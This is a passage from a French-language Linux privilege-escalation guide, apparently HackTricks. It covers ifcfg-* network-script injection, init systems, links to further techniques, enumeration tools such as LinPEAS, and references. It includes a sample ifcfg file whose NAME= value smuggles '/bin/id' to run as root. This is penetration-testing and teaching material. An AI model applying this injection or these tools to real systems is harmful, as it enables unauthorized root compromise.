**Référence de la vulnérabilité :** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Un fichier `ifcfg-*` mérite d’être examiné si un utilisateur disposant de privilèges moindres peut le créer ou le modifier **et** qu’un mécanisme privilégié d’activation réseau lit ce fichier précis. Vérifiez les permissions effectives du fichier et du répertoire, l’interface sélectionnée, l’implémentation de `ifup`/`ifdown` installée et l’identité de la personne ou du processus qui l’exécute. Un fichier modifiable ne provoque pas à lui seul une exécution. Le [guide réseau RHEL 7 de Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) distingue les anciens scripts réseau de NetworkManager : ce dernier ne déclenche pas à lui seul les premiers. La [documentation de RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) indique que ses commandes `ifup`/`ifdown` par défaut utilisent NetworkManager, tandis que le paquet facultatif de compatibilité fournit des scripts shell.

Sur un système utilisant réellement les anciens scripts avec des privilèges élevés, une affectation `ifcfg-*` non protégée par des guillemets et interprétée par le shell, telle que `NAME=`, peut ouvrir la voie à l’exécution de code. Vérifiez l’analyseur, la valeur et le chemin d’activation exacts ; ne déduisez pas une interprétation par le shell à partir du nom de fichier ou de la présence de NetworkManager. Un script intermédiaire autorisé par sudo qui écrit les données fournies par l’appelant dans un fichier `ifcfg-*`, puis appelle l’ancien `ifup`, constitue une autre voie vers cette faille, même si l’appelant ne peut pas modifier directement le fichier.

Par exemple : _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Notez l’espace entre Network et /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd et rc.d**

Le répertoire `/etc/init.d` contient des **scripts** pour System V init (SysVinit), le **système classique de gestion des services sous Linux**. Il comprend des scripts permettant de `start`, `stop`, `restart` et parfois `reload` des services. Ces scripts peuvent être exécutés directement ou par l’intermédiaire de liens symboliques présents dans `/etc/rc?.d/`. Sur les systèmes Red Hat, un autre chemin est `/etc/rc.d/init.d`.

En revanche, `/etc/init` est associé à **Upstart**, un système de **gestion des services** plus récent, introduit par Ubuntu et utilisant des fichiers de configuration pour gérer les services. Malgré le passage à Upstart, les scripts SysVinit sont toujours utilisés parallèlement aux configurations Upstart, grâce à une couche de compatibilité intégrée à Upstart.

**systemd** s’impose comme un gestionnaire moderne de l’initialisation et des services, offrant des fonctionnalités avancées comme le démarrage de démons à la demande, la gestion du montage automatique et les instantanés de l’état du système. Il organise les fichiers dans `/usr/lib/systemd/` pour les paquets de la distribution et dans `/etc/systemd/system/` pour les modifications des administrateurs, simplifiant ainsi l’administration du système.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Autres astuces

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Élévation de privilèges via NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Échapper aux shells restreints


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vManage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Frameworks de rootage Android : abus du canal de gestionnaire

Les frameworks de rootage Android interceptent généralement un appel système pour exposer des fonctionnalités privilégiées du noyau à un gestionnaire en espace utilisateur. Une authentification faible du gestionnaire (par exemple, des vérifications de signature fondées sur l’ordre des descripteurs de fichiers ou des mots de passe peu robustes) peut permettre à une application locale d’usurper l’identité du gestionnaire et d’obtenir les privilèges root sur des appareils déjà rootés. Pour en savoir plus et connaître les détails de l’exploitation, consultez :


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Découverte de services VMware Tools par expression régulière menant à une élévation de privilèges locale (CWE-426) via exec (CVE-2025-41244)

La découverte de services pilotée par expression régulière dans VMware Tools/Aria Operations peut extraire un chemin binaire des lignes de commande des processus et l’exécuter avec -v dans un contexte privilégié. Des motifs trop permissifs (par exemple, utilisant \S) peuvent correspondre à des processus d’écoute placés par un attaquant dans des emplacements accessibles en écriture (par exemple, /tmp/httpd), entraînant une exécution en tant que root (CWE-426, chemin de recherche non fiable).<sup>[[27]](#references)</sup>

Pour en savoir plus et découvrir un motif généralisé applicable à d’autres piles de découverte et de surveillance, consultez :

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Protections de sécurité du noyau

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Aide supplémentaire

[Binaires statiques d’Impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Outils d’élévation de privilèges Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Meilleur outil pour rechercher des vecteurs d’élévation locale de privilèges sous Linux :** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum** : [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(option -t)\
**Enumy** : [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix Privesc Check :** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux Priv Checker :** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot :** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop :** Énumère les vulnérabilités du noyau sous Linux et macOS [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit :** _**multi/recon/local_exploit_suggester**_\
**Linux Exploit Suggester :** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (accès physique) :** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Compilation d’autres scripts** : [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [0xdf – HTB Planning (élévation de privilèges via l’interface Crontab, réutilisation des identifiants zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era : charge utile .text_sig falsifiée pour un outil de surveillance exécuté par cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025 : contournement de Neighborhood Watch (détournement de sudo env_keep PATH)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Notions de base sur l’escalade de privilèges sous Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Guide d’escalade de privilèges sous Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Attaque et défense : techniques d’escalade de privilèges sous Linux en 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Personne ne s’attend à une exécution de commande!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (escalade de privilèges sous Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Parcours des exercices pratiques - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation : astuces pour l’escalade de privilèges sous Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i : outil d’énumération et d’escalade de privilèges sous Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [Qu’est-ce qu’un socket ?](https://www.linux.com/news/what-socket/)
- [15] [Compte rendu de Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Accéder au D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Escalade de privilèges sous Linux via les exécutables SUID](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, partie 2 – Escalade de privilèges sous Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Comment gérer les ACL sous Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Accès root sur Red Hat/CentOS via network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Qu’est-ce que systemd ?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (injection arithmétique Bash via les journaux, chaîne complète)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Manuel GNU Bash – BASH_ENV (fichier de démarrage non interactif)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Environnement HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + élévation de privilèges via lien symbolique TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (copie cron via pg_basebackup → bash SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Vous le nommez, VMware le fait monter en privilèges (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463 : élévation de privilèges via le chroot de sudo](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Vulnérabilités d’élévation de privilèges CVE-2025-32462 et CVE-2025-32463 de sudo](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB : Browsed](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Répertoires de dépôt PYC](https://peps.python.org/pep-3147/)
- [32] [Documentation Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit, problème nº 74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet de @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Journalisation des mots de passe sous Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Détails d’une condition de concurrence de logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Documentation Python 3.10 – `site` et fichiers de configuration des chemins](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB : SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
